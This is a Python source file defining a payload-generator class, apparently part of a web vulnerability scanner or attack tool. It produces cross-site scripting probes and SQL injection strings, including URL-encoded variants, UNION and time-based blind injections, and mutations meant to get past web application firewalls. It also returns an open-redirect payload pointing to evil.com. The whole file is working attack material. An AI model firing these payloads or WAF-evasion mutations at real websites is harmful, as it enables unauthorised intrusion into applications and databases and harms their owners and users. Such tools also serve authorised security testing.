import random
import string
import urllib.parse


class PayloadEngine:

    def __init__(self):
        pass

    # --------------------------------
    # PUBLIC GENERATOR
    # --------------------------------
    def generate(self, category):

        if category == "xss":
            return self._generate_xss_payloads()

        if category == "sqli":
            return self._generate_sqli_payloads()

        if category == "redirect":
            return self._generate_redirect_payload()

        return []

    # --------------------------------
    # XSS PAYLOADS (Adaptive)
    # --------------------------------
    def _generate_xss_payloads(self):

        token = self._random_token()

        base_payloads = [
            f"<script>alert('{token}')</script>",
            f"'><script>alert('{token}')</script>",
            f"\" onmouseover=alert('{token}') x=\"",
            f"<img src=x onerror=alert('{token}')>"
        ]

        # Add encoded versions
        encoded_payloads = [
            urllib.parse.quote(payload) for payload in base_payloads
        ]

        return base_payloads + encoded_payloads

   
    # --------------------------------
    # SQLI PAYLOADS (Adaptive + Blind)
    # --------------------------------
    def _generate_sqli_payloads(self):

        token = self._random_token()

        base_payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "' UNION SELECT NULL--",
            f"' OR '{token}'='{token}"
        ]

        # Mutation (WAF bypass style)
        mutated = [
            payload.replace(" ", "/**/")
            for payload in base_payloads
        ]

        # Time-based blind payloads
        blind_payloads = [
            "' OR SLEEP(5)--",
            "'; WAITFOR DELAY '0:0:5'--",
            "'||(SELECT pg_sleep(5))--"
        ]

        return base_payloads + mutated + blind_payloads



        # --------------------------------
    # WAF BYPASS MUTATION
    # --------------------------------
    def mutate_for_waf(self, payload):

        mutations = []

        # Basic comment bypass
        mutations.append(payload.replace(" ", "/**/"))

        # URL encoding
        mutations.append(payload.replace("'", "%27"))

        # Case flipping
        mutations.append(payload.upper())

        # Inline comment injection
        mutations.append(payload.replace("OR", "O/**/R"))

        return mutations

    # --------------------------------
    # REDIRECT PAYLOAD
    # --------------------------------
    def _generate_redirect_payload(self):

        return ["https://evil.com"]

    # --------------------------------
    # RANDOM TOKEN
    # --------------------------------
    def _random_token(self, length=6):

        return ''.join(
            random.choices(string.ascii_letters, k=length)
        )